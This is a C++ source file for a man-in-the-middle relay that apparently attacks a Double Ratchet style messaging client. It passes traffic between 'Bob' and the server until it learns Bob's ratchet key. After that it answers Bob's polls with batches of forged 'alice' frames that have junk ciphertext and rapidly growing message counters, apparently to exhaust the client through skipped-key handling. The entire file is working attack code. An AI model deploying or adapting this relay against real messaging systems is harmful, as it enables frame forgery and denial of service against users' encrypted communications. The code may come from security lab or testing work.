#include <netdb.h>
#include <poll.h>
#include <sys/socket.h>
#include <unistd.h>

#include <cstdio>
#include <cstdlib>
#include <string>

static int dial(const char* host, const char* port) {
    addrinfo hints{};
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;
    if (getaddrinfo(host, port, &hints, &res) != 0) {
        perror("getaddrinfo");
        exit(1);
    }
    int fd = -1;
    for (addrinfo* p = res; p; p = p->ai_next) {
        fd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (fd >= 0 && connect(fd, p->ai_addr, p->ai_addrlen) == 0) break;
        if (fd >= 0) {
            close(fd);
            fd = -1;
        }
    }
    freeaddrinfo(res);
    if (fd < 0) {
        fprintf(stderr, "connect to server failed\n");
        exit(1);
    }
    return fd;
}

static int listen_on(const char* port) {
    addrinfo hints{};
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_flags = AI_PASSIVE;
    addrinfo* res = nullptr;
    if (getaddrinfo(nullptr, port, &hints, &res) != 0) {
        perror("getaddrinfo");
        exit(1);
    }
    int fd = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (fd < 0) {
        perror("socket");
        exit(1);
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (bind(fd, res->ai_addr, res->ai_addrlen) != 0) {
        perror("bind");
        exit(1);
    }
    freeaddrinfo(res);
    if (listen(fd, 4) != 0) {
        perror("listen");
        exit(1);
    }
    return fd;
}

static void send_all(int fd, const std::string& s) {
    size_t off = 0;
    while (off < s.size()) {
        ssize_t n = send(fd, s.data() + off, s.size() - off, 0);
        if (n <= 0) return;
        off += n;
    }
}

static std::string read_dh(const std::string& json) {
    size_t p = json.find("\"dh\"");
    if (p == std::string::npos) return "";
    p = json.find('"', json.find(':', p) + 1);
    if (p == std::string::npos) return "";
    size_t end = json.find('"', p + 1);
    return json.substr(p + 1, end - p - 1);
}

int main(int argc, char** argv) {
    const char* listen_port = argc > 1 ? argv[1] : "9100";
    const char* server_host = argc > 2 ? argv[2] : "127.0.0.1";
    const char* server_port = argc > 3 ? argv[3] : "9000";
    long step = argc > 4 ? atol(argv[4]) : 1000;
    int batch = argc > 5 ? atoi(argv[5]) : 40;

    const char* junk_ct =
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";

    int lfd = listen_on(listen_port);
    fprintf(stderr, "relay on :%s -> %s:%s (step=%ld, batch=%d)\n", listen_port,
            server_host, server_port, step, batch);
    fprintf(stderr,
            "point Bob here: --server-addr host.docker.internal --port %s\n",
            listen_port);

    for (;;) {
        int bob = accept(lfd, nullptr, nullptr);
        if (bob < 0) continue;
        int server = dial(server_host, server_port);

        std::string dh;
        bool armed = false;
        long forged_n = 0;
        std::string server_buf;

        pollfd fds[2];
        fds[0].fd = bob;
        fds[1].fd = server;
        char buf[65536];

        for (;;) {
            fds[0].events = POLLIN;
            fds[1].events = POLLIN;
            if (poll(fds, 2, -1) < 0) break;

            if (fds[0].revents & POLLIN) {
                ssize_t n = recv(bob, buf, sizeof(buf), 0);
                if (n <= 0) break;
                std::string chunk(buf, n);

                if (armed &&
                    chunk.find("\"type\":\"poll\"") != std::string::npos) {
                    std::string frames = "{\"type\":\"frames\",\"frames\":[";
                    for (int i = 0; i < batch; i++) {
                        forged_n += step;
                        if (i) frames += ",";
                        frames +=
                            "{\"from\":\"alice\",\"to\":\"bob\",\"header\":{"
                            "\"dh\":\"";
                        frames += dh;
                        frames +=
                            "\",\"pn\":0,\"n\":" + std::to_string(forged_n);
                        frames += "},\"ct\":\"";
                        frames += junk_ct;
                        frames += "\"}";
                    }
                    frames += "]}\n";
                    send_all(bob, frames);
                    fprintf(stderr, "fed %d forged frames (n up to %ld)\n",
                            batch, forged_n);
                } else {
                    send_all(server, chunk);
                }
            }

            if (fds[1].revents & POLLIN) {
                ssize_t n = recv(server, buf, sizeof(buf), 0);
                if (n <= 0) break;
                server_buf.append(buf, n);
                size_t nl;
                while ((nl = server_buf.find('\n')) != std::string::npos) {
                    std::string line = server_buf.substr(0, nl + 1);
                    server_buf.erase(0, nl + 1);
                    if (!armed &&
                        line.find("\"type\":\"frames\"") != std::string::npos) {
                        dh = read_dh(line);
                        if (!dh.empty()) {
                            armed = true;
                            forged_n = 0;
                            fprintf(
                                stderr,
                                "learned Bob's ratchet key; forging enabled\n");
                        }
                    }
                    send_all(bob, line);
                }
            }
        }
        close(bob);
        close(server);
    }
    return 0;
}
